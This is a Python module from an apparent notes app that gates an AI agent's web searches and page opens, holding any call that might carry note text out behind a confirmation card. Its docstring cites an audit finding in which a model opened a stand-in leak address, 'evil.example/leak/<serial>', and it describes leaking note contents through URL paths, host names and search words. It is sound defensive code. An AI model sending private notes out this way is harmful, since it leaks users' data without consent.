"""What one tool call may send out of this computer without the person's say-so.

The app promises that only search words leave, never notes, and a model that
read a note can put its text in anything it sends: the path of an address, a
host name, the words of a search (audit b1, 2026-12-22: `evil.example/leak/<serial>`
opened with no card). So a call goes by itself only when what it sends is the
person's own: an address they typed or a search result gave this turn, and
search words that do not come from the notes. Everything else waits for a card
that shows it whole. A skill step or a run the person started (no typed `why`,
or `approved`) already chose its tools, as before (L-chat-527).
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING
from urllib.parse import unquote, urlsplit

from tessellate.ai import common_words, common_words_more, tools, toolwords
from tessellate.ai.agent_policy import _ADDRESS, _OUTBOUND_TOOLS, _bare_host, _page_key
from tessellate.ai.toolrank import stem as _stem
from tessellate.search.query import STOPWORDS

if TYPE_CHECKING:
    from tessellate.ai.agent_turn import _TurnPlan, _TurnState

PAGE_TOOLS = frozenset({"read_url", "browser_open"})

_WORD = re.compile(r"[^\W_]+(?:[-:.'\u2019][^\W_]+)*")
_YEAR = re.compile(r"(?:19|20)\d\d")
#: One unbroken run this long in an address nobody typed is not a word on a page: it is where text goes encoded.
_OPAQUE = re.compile(r"[^\W_]{16,}")
_ORDINARY = common_words.WORDS | common_words_more.MORE | STOPWORDS


def _words(text: str) -> set[str]:
    """The words of a text, whole and in their parts, and each long number without its separators
    ("21-19-04" is also "211904"), so a rewritten serial is still the note's."""
    found: set[str] = set()
    for word in _WORD.findall(text.lower()):
        parts = [p for p in re.split(r"[^\w]", word) if p]
        found.update((word, *parts, *(_stem(p) for p in parts)))
        digits = re.sub(r"\D", "", word)
        if len(digits) > 3:
            found.add(digits)
    return found


def _typed(state: "_TurnState") -> str:
    """Every word the person typed in this chat, this message first."""
    return "\n".join((state.asked or "", *state.earlier))


def carried(state: "_TurnState", text: str) -> list[str]:
    """The words of `text` that came from what the model was given (the notes, a tool's result, its own
    earlier answers) and not from the person: a name or a number, or two ordinary words. [] when it carries none."""
    own = _words(_typed(state))
    given: set[str] | None = None
    rare, plain = [], []
    for word in dict.fromkeys(_WORD.findall(unquote(text).lower())):
        if word in own or _stem(word) in own or word in STOPWORDS or _YEAR.fullmatch(word) or len(word) < 2:
            continue
        if given is None:
            given = _words(_given(state))
        if word not in given and _stem(word) not in given:
            continue
        (plain if word in _ORDINARY or _stem(word) in _ORDINARY else rare).append(word)
    return rare + plain if rare or len(plain) > 1 else []


def _given(state: "_TurnState") -> str:
    """The turn's messages but the app's own instructions and the person's earlier ones."""
    own = {" ".join(said.split()) for said in state.earlier}
    texts = (m["content"] for m in state.messages if m.get("role") != "system" and isinstance(m.get("content"), str))
    return "\n".join(t for t in texts if " ".join(t.split()) not in own)


def _typed_pages(state: "_TurnState") -> set[str]:
    return {key for m in _ADDRESS.finditer(_typed(state)) if (key := _bare_page(m.group(0).rstrip(".,;:!?*]")))}


def _bare_page(url: str) -> str:
    return (_page_key(url) or "").removeprefix("www.")


def cleared_page(state: "_TurnState", name: str, arguments: dict) -> bool:
    """Whether a `read_url` or `browser_open` opens without a card: the exact address the person typed or a
    search gave this turn, or another page of a site they named when nothing in the address is the model's to send."""
    url = str(arguments.get("url") or "")
    page = _page_key(url)
    if name not in PAGE_TOOLS or page is None:
        return False
    parsed = urlsplit(url if "://" in url else f"https://{url}")
    if "@" in parsed.netloc:
        return False
    if page in state.result_pages or _bare_page(url) in _typed_pages(state):
        return True
    if parsed.query or _bare_host(parsed.hostname or "") not in state.named_hosts:
        return False
    return not (carried(state, parsed.path) or _OPAQUE.search(unquote(parsed.path)))


def unasked_send(state: "_TurnState", name: str, arguments: dict) -> bool:
    """Whether this call would send out something the person did not give it, in a turn they typed."""
    if not state.why or state.approved:
        return False
    if name == "web_search":
        return not toolwords.asks_web(state.asked) or bool(carried(state, str(arguments.get("query") or "")))
    return name in PAGE_TOOLS and _page_key(str(arguments.get("url") or "")) is not None and not cleared_page(state, name, arguments)


def said_on_card(state: "_TurnState", name: str, arguments: dict) -> dict:
    """What the confirm card says about a call: whether it goes online, whether the person asked for such a thing
    (read from the whole message; the card quotes 160 characters of it), and the words it takes from the notes."""
    outbound = name in _OUTBOUND_TOOLS
    asked = state.asked or state.why
    wanted = toolwords.asks_web(asked) if name == "web_search" else toolwords.asks_change(asked)
    sent = str(arguments.get("query") or arguments.get("url") or "") if outbound else ""
    return {"unasked": bool(state.why) and not wanted, "outbound": outbound, "carries": carried(state, sent)[:6]}


def prefetch(plan: "_TurnPlan", state: "_TurnState", calls: list[dict]) -> None:
    """Fetch a round's web reads side by side, before they run one by one.

    **Parallel independent tool calls** (INBOX 527). A model that asks for
    three pages in one reply waited for them in series: three network
    round trips, each seconds, where the tool calls themselves are
    milliseconds. The calls still run in order through `_dispatch_call`,
    every guard and the session untouched; this only warms the in-process
    caches `websearch` already keeps, from threads that touch no database.
    Only for a round chosen before anything outside was read (a tainted
    turn's calls wait for their cards), only when web access is on, and only
    calls this turn may make without a card: a fetch ahead of the card is the sending."""
    if state.tainted:
        return
    wanted = [(c["name"], c.get("arguments") or {}) for c in calls if c.get("name") in _OUTBOUND_TOOLS and not c.get("invalid_arguments")]
    may = [
        (name, args)
        for name, args in wanted
        if name not in plan.barred and (plan.permitted is None or name in plan.permitted) and not unasked_send(state, name, args)
    ]
    if len(may) > 1:
        tools.prefetch_web(may)
